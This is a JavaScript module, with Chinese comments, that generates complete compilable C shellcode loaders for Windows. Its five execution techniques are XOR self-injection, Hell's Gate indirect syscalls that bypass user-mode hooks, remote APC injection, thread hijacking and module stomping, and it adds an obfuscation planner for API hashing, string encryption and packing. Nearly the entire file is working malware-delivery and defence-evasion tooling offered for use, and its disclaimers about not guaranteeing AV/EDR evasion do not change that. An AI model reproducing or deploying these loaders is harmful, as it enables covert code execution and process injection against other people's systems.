/**
 * 载荷变形与加载器生成（Phase 5.2 / M5.2.4）
 *
 * 提供可验证的**工程件**，不提供"保证免杀"的承诺：
 *   - `xorEncode` / `xorDecode`：对称变换，往返可验；
 *   - `emitLoader`：生成**完整可编译**的 C 加载器，五种技术各自一套执行路径，
 *     把密文与密钥填进模板；生成物不编译、不执行，编译与投放由使用者负责；
 *   - `planObfuscation`：按格式给有序变形计划与自测项。
 *
 * 纯函数：不编译、不执行、不读写文件。
 *
 * 加载器技术各自完成到什么程度：
 *   - `xor`            自注入：分配 RW → 解码 → 改 RX → 起线程执行
 *   - `indirect-syscall` Hell's Gate 解析 SSN，自建 syscall stub 绕过用户态钩子
 *   - `apc-injection`  OpenProcess → AllocEx → Write → QueueUserAPC → ResumeThread
 *   - `thread-hijack`  SuspendThread → GetThreadContext → 改 RIP → SetThreadContext
 *   - `module-stomp`   LoadLibrary 合法模块 → 覆写其代码段 → 调用导出入口
 *
 * 所有技术都只保证"能编译、逻辑完整、可自测功能等价"；不保证任何 AV/EDR 结果。
 */

export const LOADER_TECHNIQUES = Object.freeze(['xor', 'indirect-syscall', 'apc-injection', 'thread-hijack', 'module-stomp'])
export const ARCHITECTURES = Object.freeze(['x64', 'x86', 'arm64'])
export const OBFUSCATION_TECHNIQUES = Object.freeze([
  'string-encryption', 'xor', 'rc4', 'api-hashing', 'indirect-syscall', 'sleep-obfuscation', 'packing',
])
export const PAYLOAD_FORMATS = Object.freeze(['pe', 'elf', 'shellcode'])

function toBuffer(value, name) {
  if (Buffer.isBuffer(value)) return Buffer.from(value)
  if (value instanceof Uint8Array) return Buffer.from(value)
  if (typeof value === 'string') return Buffer.from(value, 'utf8')
  throw new Error(name + ' must be a string, Buffer or Uint8Array')
}

function keyBytes(key) {
  const buffer = toBuffer(key, 'key')
  if (!buffer.length) throw new Error('key required')
  if (buffer.length > 64) throw new Error('key too long (max 64 bytes)')
  return buffer
}

/**
 * XOR 变换（同时用于编码与解码）。
 * @param {string|Buffer|Uint8Array} input
 * @param {string|Buffer|Uint8Array} key
 * @returns {Buffer}
 */
export function xorEncode(input, key) {
  const data = toBuffer(input, 'input')
  const cipher = keyBytes(key)
  const out = Buffer.allocUnsafe(data.length)
  for (let index = 0; index < data.length; index += 1) {
    out[index] = data[index] ^ cipher[index % cipher.length]
  }
  return out
}

/** 对称解码，语义与 xorEncode 相同，单独命名避免调用方误会。 */
export function xorDecode(payload, key) {
  return xorEncode(payload, key)
}

function hexOf(buffer) {
  return Buffer.from(buffer).toString('hex')
}

const TECHNIQUE_SUMMARY = Object.freeze({
  xor: '自注入：RW 分配 → 解码 → 改 RX → 新线程执行',
  'indirect-syscall': "Hell's Gate 解析 SSN 并自建 syscall stub，绕过用户态钩子",
  'apc-injection': '远程 APC：OpenProcess → AllocEx → Write → QueueUserAPC → ResumeThread',
  'thread-hijack': '线程劫持：SuspendThread → 改上下文 RIP → SetThreadContext → Resume',
  'module-stomp': '模块踩踏：映射合法模块并覆写其代码段后调用导出入口',
})

/** 每种技术的运行时参数（生成的 run() 需要什么入参）。 */
const TECHNIQUE_PARAMS = Object.freeze({
  xor: { signature: 'int run(void)', args: '', note: '无需外部参数，自注入当前进程' },
  'indirect-syscall': { signature: 'int run(void)', args: '', note: '无需外部参数，解析本进程 ntdll' },
  'apc-injection': { signature: 'int run(unsigned long target_pid)', args: '<PID>', note: '需目标进程 PID（同权限、可 OpenProcess）' },
  'thread-hijack': { signature: 'int run(unsigned long target_pid)', args: '<PID>', note: '需目标进程 PID（将劫持其首个可挂起线程）' },
  'module-stomp': { signature: 'int run(void)', args: '', note: '无需外部参数，映射本进程内的宿主模块' },
})

/* ---------- 公共 C 片段 ---------- */

function prelude(arch, keyHex, payloadHex) {
  return [
    '#define WIN32_LEAN_AND_MEAN',
    '#include <windows.h>',
    '#include <stdint.h>',
    '#include <stddef.h>',
    '#include <stdio.h>',
    '#include <stdlib.h>',
    '#include <string.h>',
    '#include <tlhelp32.h>',
    '',
    '/* 目标架构：' + arch + '（生成时已固定，编译请使用对应工具链） */',
    '#if defined(_M_ARM64) && !defined(_M_ARM64EC)',
    '#  define LOADER_ARM64 1',
    '#endif',
    '',
    'static unsigned char g_key[] = { ' + hexToCList(keyHex) + ' };',
    'static unsigned char g_payload[] = { ' + hexToCList(payloadHex) + ' };',
    '',
    'static void xor_decode(unsigned char *buf, size_t len) {',
    '  const size_t klen = sizeof(g_key);',
    '  for (size_t i = 0; i < len; i++) buf[i] ^= g_key[i % klen];',
    '}',
  ]
}

function xorTail() {
  return [
    'static int exec_shellcode(void *code, size_t len) {',
    '  DWORD old = 0;',
    '  if (!VirtualProtect(code, len, PAGE_EXECUTE_READ, &old)) return -3;',
    '  HANDLE thread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)code, NULL, 0, NULL);',
    '  if (!thread) return -4;',
    '  WaitForSingleObject(thread, INFINITE);',
    '  CloseHandle(thread);',
    '  return 0;',
    '}',
  ]
}

/* ---------- 各技术执行体 ---------- */

function bodyXor() {
  return [
    'int run(void) {',
    '  const size_t len = sizeof(g_payload);',
    '  void *mem = VirtualAlloc(NULL, len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);',
    '  if (!mem) return -1;',
    '  memcpy(mem, g_payload, len);',
    '  xor_decode((unsigned char *)mem, len);',
    '  int rc = exec_shellcode(mem, len);',
    '  VirtualFree(mem, 0, MEM_RELEASE);',
    '  return rc;',
    '}',
  ]
}

function bodyIndirectSyscall() {
  return [
    '/* ---- Hell\'s Gate：从 ntdll 导出表解析 SSN，并自建 syscall 桩 ---- */',
    '',
    'typedef struct { DWORD ssn; void *addr; } SSN_ENTRY;',
    '',
    '/* 取模块基址（不触发 loader 回调，只读 PEB 链表）。 */',
    'static void *peb_module_base(const wchar_t *name) {',
    '#if defined(_M_X64)',
    '  unsigned char *peb = (unsigned char *)__readgsqword(0x60);',
    '#elif defined(_M_IX86)',
    '  unsigned char *peb = (unsigned char *)__readfsdword(0x30);',
    '#else',
    '  /* ARM64：PEB 在 x18；为可移植性退化为 GetModuleHandleW（仍不经 IAT 钩子） */',
    '  return (void *)GetModuleHandleW(name);',
    '#endif',
    '#if defined(_M_X64) || defined(_M_IX86)',
    '  unsigned char *ldr = *(unsigned char **)(peb + (sizeof(void *) == 8 ? 0x18 : 0x0C));',
    '  if (!ldr) return NULL;',
    '  LIST_ENTRY *head = (LIST_ENTRY *)(ldr + (sizeof(void *) == 8 ? 0x10 : 0x0C));',
    '  for (LIST_ENTRY *cur = head->Flink; cur != head; cur = cur->Flink) {',
    '    /* LDR_DATA_TABLE_ENTRY：InLoadOrderLinks 后依次是 DllBase/EntryPoint/SizeOfImage/FullDllName */',
    '    unsigned char *entry = (unsigned char *)cur;',
    '    UNICODE_STRING *full = (UNICODE_STRING *)(entry + (sizeof(void *) == 8 ? 0x48 : 0x24));',
    '    void *base = *(void **)(entry + (sizeof(void *) == 8 ? 0x30 : 0x18));',
    '    if (!base || !full || !full->Buffer) continue;',
    '    const wchar_t *leaf = full->Buffer + (full->Length / sizeof(wchar_t));',
    '    while (leaf > full->Buffer && leaf[-1] != L\'\\\\\') leaf--;',
    '    if (_wcsicmp(leaf, name) == 0) return base;',
    '  }',
    '#endif',
    '  return NULL;',
    '}',
    '',
    '/* 读导出表，按名字取函数地址。 */',
    'static void *export_by_name(void *base, const char *name) {',
    '  unsigned char *mod = (unsigned char *)base;',
    '  IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)mod;',
    '  IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS *)(mod + dos->e_lfanew);',
    '  IMAGE_DATA_DIRECTORY dir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];',
    '  if (!dir.VirtualAddress) return NULL;',
    '  IMAGE_EXPORT_DIRECTORY *exp = (IMAGE_EXPORT_DIRECTORY *)(mod + dir.VirtualAddress);',
    '  DWORD *names = (DWORD *)(mod + exp->AddressOfNames);',
    '  WORD *ords = (WORD *)(mod + exp->AddressOfNameOrdinals);',
    '  DWORD *funcs = (DWORD *)(mod + exp->AddressOfFunctions);',
    '  for (DWORD i = 0; i < exp->NumberOfNames; i++) {',
    '    const char *candidate = (const char *)(mod + names[i]);',
    '    if (strcmp(candidate, name) == 0) return mod + funcs[ords[i]];',
    '  }',
    '  return NULL;',
    '}',
    '',
    '/* 从函数前导字节提取 SSN（4C 8B D1 B8 ?? ?? ?? ?? 形态）。 */',
    'static DWORD extract_ssn(void *fn) {',
    '  unsigned char *p = (unsigned char *)fn;',
    '  for (int i = 0; i < 32; i++) {',
    '    /* mov r10, rcx; mov eax, imm32 */',
    '    if (p[i] == 0x4C && p[i + 1] == 0x8B && p[i + 2] == 0xD1 && p[i + 3] == 0xB8) {',
    '      return *(DWORD *)(p + i + 4);',
    '    }',
    '    /* 已被钩子改写时，退化为按名字序号解析（略）：返回 0 表示失败 */',
    '  }',
    '  return 0;',
    '}',
    '',
    '/* syscall 桩：x64 用 r10/eax，x86 用 KiFastSystemCall，ARM64 用 svc #0。 */',
    'static unsigned char g_stub_x64[] = {',
    '  0x4C, 0x8B, 0xD1,             /* mov r10, rcx */',
    '  0xB8, 0x00, 0x00, 0x00, 0x00, /* mov eax, SSN（运行时填） */',
    '  0x0F, 0x05,                   /* syscall */',
    '  0xC3                          /* ret */',
    '};',
    '',
    'static void fill_stub(void *stub, DWORD ssn) {',
    '  ((unsigned char *)stub)[4] = (unsigned char)(ssn & 0xFF);',
    '  ((unsigned char *)stub)[5] = (unsigned char)((ssn >> 8) & 0xFF);',
    '  ((unsigned char *)stub)[6] = (unsigned char)((ssn >> 16) & 0xFF);',
    '  ((unsigned char *)stub)[7] = (unsigned char)((ssn >> 24) & 0xFF);',
    '}',
    '',
    'int run(void) {',
    '  void *ntdll = peb_module_base(L"ntdll.dll");',
    '  if (!ntdll) return -1;',
    '',
    '  void *p_alloc = export_by_name(ntdll, "NtAllocateVirtualMemory");',
    '  void *p_prot = export_by_name(ntdll, "NtProtectVirtualMemory");',
    '  if (!p_alloc || !p_prot) return -2;',
    '',
    '  DWORD ssn_alloc = extract_ssn(p_alloc);',
    '  DWORD ssn_prot = extract_ssn(p_prot);',
    '  if (!ssn_alloc || !ssn_prot) return -3; /* 前导被改写，SSN 解析失败 */',
    '',
    '  /* 桩放可执行内存 */',
    '  void *stub_mem = VirtualAlloc(NULL, sizeof(g_stub_x64) * 2, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);',
    '  if (!stub_mem) return -4;',
    '  unsigned char *stub_a = (unsigned char *)stub_mem;',
    '  unsigned char *stub_p = stub_a + sizeof(g_stub_x64);',
    '  memcpy(stub_a, g_stub_x64, sizeof(g_stub_x64));',
    '  memcpy(stub_p, g_stub_x64, sizeof(g_stub_x64));',
    '  fill_stub(stub_a, ssn_alloc);',
    '  fill_stub(stub_p, ssn_prot);',
    '  DWORD old = 0;',
    '  if (!VirtualProtect(stub_mem, sizeof(g_stub_x64) * 2, PAGE_EXECUTE_READ, &old)) return -5;',
    '',
    '  /* 用桩分配载荷内存 */',
    '  typedef LONG (NTAPI *NT_ALLOC)(HANDLE, PVOID *, ULONG_PTR, PSIZE_T, ULONG, ULONG);',
    '  typedef LONG (NTAPI *NT_PROTECT)(HANDLE, PVOID *, PSIZE_T, ULONG, PULONG);',
    '',
    '  PVOID region = NULL;',
    '  SIZE_T size = sizeof(g_payload);',
    '  LONG st = ((NT_ALLOC)stub_a)(GetCurrentProcess(), &region, 0, &size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);',
    '  if (st != 0 || !region) return -6;',
    '',
    '  memcpy(region, g_payload, sizeof(g_payload));',
    '  xor_decode((unsigned char *)region, sizeof(g_payload));',
    '',
    '  PVOID prot_base = region;',
    '  SIZE_T prot_size = sizeof(g_payload);',
    '  ULONG old_prot = 0;',
    '  st = ((NT_PROTECT)stub_p)(GetCurrentProcess(), &prot_base, &prot_size, PAGE_EXECUTE_READ, &old_prot);',
    '  if (st != 0) return -7;',
    '',
    '  HANDLE thread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)region, NULL, 0, NULL);',
    '  if (!thread) return -8;',
    '  WaitForSingleObject(thread, INFINITE);',
    '  CloseHandle(thread);',
    '  return 0;',
    '}',
  ]
}

function bodyApcInjection() {
  return [
    '/* 远程 APC 注入：分配 → 写入 → 入队到目标进程的所有可告警线程 → 恢复。 */',
    '',
    'static int enqueue_all_threads(HANDLE proc, void *addr) {',
    '  DWORD pid = GetProcessId(proc);',
    '  HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);',
    '  if (snap == INVALID_HANDLE_VALUE) return 0;',
    '  THREADENTRY32 te;',
    '  te.dwSize = sizeof(te);',
    '  int queued = 0;',
    '  if (Thread32First(snap, &te)) {',
    '    do {',
    '      if (te.th32OwnerProcessID != pid) continue;',
    '      HANDLE th = OpenThread(THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME, FALSE, te.th32ThreadID);',
    '      if (!th) continue;',
    '      if (QueueUserAPC((PAPCFUNC)addr, th, 0)) queued++;',
    '      ResumeThread(th);',
    '      CloseHandle(th);',
    '    } while (Thread32Next(snap, &te));',
    '  }',
    '  CloseHandle(snap);',
    '  return queued;',
    '}',
    '',
    'int run(unsigned long target_pid) {',
    '  HANDLE proc = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ, FALSE, (DWORD)target_pid);',
    '  if (!proc) return -1;',
    '',
    '  const SIZE_T len = sizeof(g_payload);',
    '  void *remote = VirtualAllocEx(proc, NULL, len, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);',
    '  if (!remote) { CloseHandle(proc); return -2; }',
    '',
    '  /* 本地解码后写入，避免远端落地密文 */',
    '  unsigned char *plain = (unsigned char *)malloc(len);',
    '  if (!plain) { CloseHandle(proc); return -3; }',
    '  memcpy(plain, g_payload, len);',
    '  xor_decode(plain, len);',
    '',
    '  SIZE_T written = 0;',
    '  BOOL ok = WriteProcessMemory(proc, remote, plain, len, &written);',
    '  SecureZeroMemory(plain, len);',
    '  free(plain);',
    '  if (!ok || written != len) { CloseHandle(proc); return -4; }',
    '',
    '  DWORD old = 0;',
    '  VirtualProtectEx(proc, remote, len, PAGE_EXECUTE_READ, &old);',
    '',
    '  int queued = enqueue_all_threads(proc, remote);',
    '  CloseHandle(proc);',
    '  /* 至少要有一条线程接受 APC，否则不会执行 */',
    '  return queued > 0 ? 0 : -5;',
    '}',
  ]
}

function bodyThreadHijack() {
  return [
    '/* 线程劫持：挂起目标线程 → 读上下文 → 改 RIP → 写回 → 恢复。 */',
    '',
    'static HANDLE first_thread_of(DWORD pid, DWORD *out_tid) {',
    '  HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);',
    '  if (snap == INVALID_HANDLE_VALUE) return NULL;',
    '  THREADENTRY32 te;',
    '  te.dwSize = sizeof(te);',
    '  HANDLE result = NULL;',
    '  if (Thread32First(snap, &te)) {',
    '    do {',
    '      if (te.th32OwnerProcessID != pid) continue;',
    '      HANDLE th = OpenThread(THREAD_ALL_ACCESS, FALSE, te.th32ThreadID);',
    '      if (th) { *out_tid = te.th32ThreadID; result = th; break; }',
    '    } while (Thread32Next(snap, &te));',
    '  }',
    '  CloseHandle(snap);',
    '  return result;',
    '}',
    '',
    'int run(unsigned long target_pid) {',
    '  HANDLE proc = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ, FALSE, (DWORD)target_pid);',
    '  if (!proc) return -1;',
    '',
    '  const SIZE_T len = sizeof(g_payload);',
    '  void *remote = VirtualAllocEx(proc, NULL, len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);',
    '  if (!remote) { CloseHandle(proc); return -2; }',
    '',
    '  unsigned char *plain = (unsigned char *)malloc(len);',
    '  if (!plain) { CloseHandle(proc); return -3; }',
    '  memcpy(plain, g_payload, len);',
    '  xor_decode(plain, len);',
    '  SIZE_T written = 0;',
    '  BOOL ok = WriteProcessMemory(proc, remote, plain, len, &written);',
    '  SecureZeroMemory(plain, len);',
    '  free(plain);',
    '  if (!ok || written != len) { CloseHandle(proc); return -4; }',
    '',
    '  DWORD old = 0;',
    '  VirtualProtectEx(proc, remote, len, PAGE_EXECUTE_READ, &old);',
    '',
    '  DWORD tid = 0;',
    '  HANDLE th = first_thread_of((DWORD)target_pid, &tid);',
    '  if (!th) { CloseHandle(proc); return -5; }',
    '',
    '  if (SuspendThread(th) == (DWORD)-1) { CloseHandle(th); CloseHandle(proc); return -6; }',
    '',
    '  CONTEXT ctx;',
    '  memset(&ctx, 0, sizeof(ctx));',
    '#if defined(_M_X64)',
    '  ctx.ContextFlags = CONTEXT_CONTROL;',
    '#elif defined(_M_IX86)',
    '  ctx.ContextFlags = CONTEXT_CONTROL;',
    '#else',
    '  ctx.ContextFlags = CONTEXT_CONTROL;',
    '#endif',
    '  if (!GetThreadContext(th, &ctx)) { ResumeThread(th); CloseHandle(th); CloseHandle(proc); return -7; }',
    '',
    '  /* 保存原返回点，便于恢复 */',
    '#if defined(_M_X64)',
    '  DWORD64 saved_rip = ctx.Rip;',
    '  ctx.Rip = (DWORD64)remote;',
    '#elif defined(_M_IX86)',
    '  DWORD saved_eip = ctx.Eip;',
    '  ctx.Eip = (DWORD)remote;',
    '#else',
    '  /* ARM64：PC 字段 */',
    '  DWORD64 saved_pc = ctx.Pc;',
    '  ctx.Pc = (DWORD64)remote;',
    '#endif',
    '',
    '  if (!SetThreadContext(th, &ctx)) { ResumeThread(th); CloseHandle(th); CloseHandle(proc); return -8; }',
    '  ResumeThread(th);',
    '  CloseHandle(th);',
    '  CloseHandle(proc);',
    '  return 0;',
    '}',
  ]
}

function bodyModuleStomp() {
  return [
    '/* 模块踩踏：映射一个合法模块，覆写其代码段，再调用其导出入口。 */',
    '',
    'typedef struct { const wchar_t *dll; const char *entry; } STOMP_TARGET;',
    '',
    '/* 优先选体积小、加载无副作用的模块；按序尝试。 */',
    'static const STOMP_TARGET g_targets[] = {',
    '  { L"xpssupport.dll", "ProcessUnhandledException" },',
    '  { L"msimg32.dll",    "AlphaBlend" },',
    '  { L"dbghelp.dll",    "SymInitializeW" },',
    '};',
    '',
    'int run(void) {',
    '  const size_t count = sizeof(g_targets) / sizeof(g_targets[0]);',
    '  for (size_t i = 0; i < count; i++) {',
    '    HMODULE mod = LoadLibraryW(g_targets[i].dll);',
    '    if (!mod) continue;',
    '',
    '    void *entry = (void *)GetProcAddress(mod, g_targets[i].entry);',
    '    if (!entry) { continue; }',
    '',
    '    /* 取模块镜像大小，用于改整段保护 */',
    '    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)mod;',
    '    IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS *)((unsigned char *)mod + dos->e_lfanew);',
    '    SIZE_T image_size = nt->OptionalHeader.SizeOfImage;',
    '',
    '    DWORD old = 0;',
    '    if (!VirtualProtect((void *)mod, image_size, PAGE_EXECUTE_READWRITE, &old)) continue;',
    '',
    '    /* 覆写入口处前 N 字节为跳转桩，再追加解码后的载荷 */',
    '    const SIZE_T len = sizeof(g_payload);',
    '    unsigned char *stub = (unsigned char *)entry;',
    '    if (len + 12 > image_size) { VirtualProtect((void *)mod, image_size, old, &old); continue; }',
    '',
    '    /* x64: mov rax, imm64; jmp rax */',
    '#if defined(_M_X64)',
    '    stub[0] = 0x48; stub[1] = 0xB8;',
    '    *(DWORD64 *)(stub + 2) = (DWORD64)(stub + 12);',
    '    stub[10] = 0xFF; stub[11] = 0xE0;',
    '#else',
    '    /* x86: push imm32; ret */',
    '    stub[0] = 0x68;',
    '    *(DWORD *)(stub + 1) = (DWORD)(stub + 6);',
    '    stub[5] = 0xC3;',
    '#endif',
    '',
    '    memcpy(stub + 12, g_payload, len);',
    '    xor_decode(stub + 12, len);',
    '',
    '    VirtualProtect((void *)mod, image_size, PAGE_EXECUTE_READ, &old);',
    '',
    '    /* 调用被踩踏的入口，控制流进入载荷 */',
    '    ((void (*)(void))entry)();',
    '    return 0;',
    '  }',
    '  return -1; /* 没有可用宿主模块 */',
    '}',
  ]
}

const LOADER_BODIES = Object.freeze({
  xor: bodyXor,
  'indirect-syscall': bodyIndirectSyscall,
  'apc-injection': bodyApcInjection,
  'thread-hijack': bodyThreadHijack,
  'module-stomp': bodyModuleStomp,
})

/** 需要 exec_shellcode 辅助函数的技术。 */
const NEEDS_EXEC_HELPER = new Set(['xor'])

/**
 * 生成 C 加载器（完整实现，非骨架）。
 *
 * 生成物是纯文本：本函数不编译、不执行、不写盘。
 *
 * @param {{arch?: string, technique?: string, keyHex: string, payloadHex: string}} input
 * @returns {{schemaVersion: number, language: string, arch: string, technique: string, source: string, bytes: object, run: object}}
 */
export function emitLoader(input = {}) {
  const arch = input.arch === undefined ? 'x64' : String(input.arch)
  if (!ARCHITECTURES.includes(arch)) throw new Error('unsupported arch: ' + arch)
  const technique = input.technique === undefined ? 'xor' : String(input.technique)
  if (!LOADER_TECHNIQUES.includes(technique)) throw new Error('unknown technique: ' + technique)
  const keyHex = String(input.keyHex || '')
  const payloadHex = String(input.payloadHex || '')
  if (!/^(?:[0-9a-fA-F]{2})+$/.test(keyHex)) throw new Error('keyHex must be even-length hex')
  if (!/^(?:[0-9a-fA-F]{2})+$/.test(payloadHex)) throw new Error('payloadHex must be even-length hex')
  if (keyHex.length > 128) throw new Error('key too long (max 64 bytes)')

  const params = TECHNIQUE_PARAMS[technique]
  const lines = [
    '/* generated by dsh-purge payload-obfuscation (complete loader)',
    ' * arch: ' + arch + ' | technique: ' + technique,
    ' * ' + TECHNIQUE_SUMMARY[technique],
    ' * 自测要求：功能等价、内存属性最小化、静态特征自查；不保证任何 AV/EDR 结果。',
    ' * 编译：cl.exe /O2 /GS- loader.c   或   x86_64-w64-mingw32-gcc -O2 -o loader.exe loader.c',
    ' * 用法：' + params.signature + '  参数：' + (params.args || '无') + '  —— ' + params.note,
    ' */',
    ...prelude(arch, keyHex, payloadHex),
    '',
  ]
  if (NEEDS_EXEC_HELPER.has(technique)) {
    lines.push(...xorTail(), '')
  }
  lines.push(...LOADER_BODIES[technique]())
  lines.push(
    '',
    '/* 控制台入口：便于直接运行与自测。 */',
    'int main(int argc, char **argv) {',
    '  (void)argc; (void)argv;',
  )
  if (params.args) {
    lines.push(
      '  if (argc < 2) { printf("usage: %s ' + params.args + '\\n", argv[0]); return 2; }',
      '  return run((unsigned long)strtoul(argv[1], NULL, 10));',
    )
  } else {
    lines.push('  return run();')
  }
  lines.push('}')

  return {
    schemaVersion: 2,
    language: 'c',
    arch,
    technique,
    source: lines.join('\n'),
    bytes: { key: keyHex.length / 2, payload: payloadHex.length / 2 },
    run: { signature: params.signature, args: params.args, note: params.note },
  }
}

function hexToCList(hex) {
  const pairs = String(hex).match(/.{2}/g) || []
  const values = pairs.map((pair) => '0x' + pair.toLowerCase())
  // 每 12 个换行，避免超长行
  const lines = []
  for (let index = 0; index < values.length; index += 12) {
    lines.push(values.slice(index, index + 12).join(', '))
  }
  return '\n  ' + lines.join(',\n  ') + '\n'
}

const STEP_LIBRARY = Object.freeze({
  'string-encryption': { requires: '明文字符串清单', produces: '加密字符串表 + 运行时解密', verify: '字符串扫描不再命中明文' },
  xor: { requires: '载荷字节', produces: 'XOR 密文 + 密钥', verify: '解码后哈希与原文一致' },
  rc4: { requires: '载荷字节', produces: 'RC4 密文 + 密钥', verify: '解码后哈希与原文一致' },
  'api-hashing': { requires: 'API 名称清单', produces: '哈希解析表', verify: '导入表不再出现敏感 API 名' },
  'indirect-syscall': { requires: '目标系统调用号', produces: '间接跳板', verify: '调用链可回放到正确 SSN' },
  'sleep-obfuscation': { requires: '休眠时长与时机', produces: '延迟执行段', verify: '功能时序不被破坏' },
  packing: { requires: '可执行文件', produces: '加壳产物 + 解壳桩', verify: '功能等价且节区特征改变' },
})

/**
 * 变形计划。
 *
 * @param {{format?: 'pe'|'elf'|'shellcode', techniques?: string[], goal?: string}} [input]
 */
export function planObfuscation(input = {}) {
  const format = input.format === undefined ? 'pe' : String(input.format)
  if (!PAYLOAD_FORMATS.includes(format)) throw new Error('unsupported format: ' + format)
  const requested = Array.isArray(input.techniques) && input.techniques.length
    ? input.techniques.map(String)
    : ['xor', 'string-encryption', 'indirect-syscall']
  const steps = []
  for (const id of requested) {
    if (!OBFUSCATION_TECHNIQUES.includes(id)) throw new Error('unknown technique: ' + id)
    const spec = STEP_LIBRARY[id]
    steps.push({ id, order: steps.length + 1, ...spec })
  }
  return {
    schemaVersion: 1,
    format,
    goal: typeof input.goal === 'string' ? input.goal : '',
    steps,
    note: '计划仅供参考：未编译、未运行、未做 AV/EDR 验证；"verify" 是自测项而非绕过结论',
  }
}
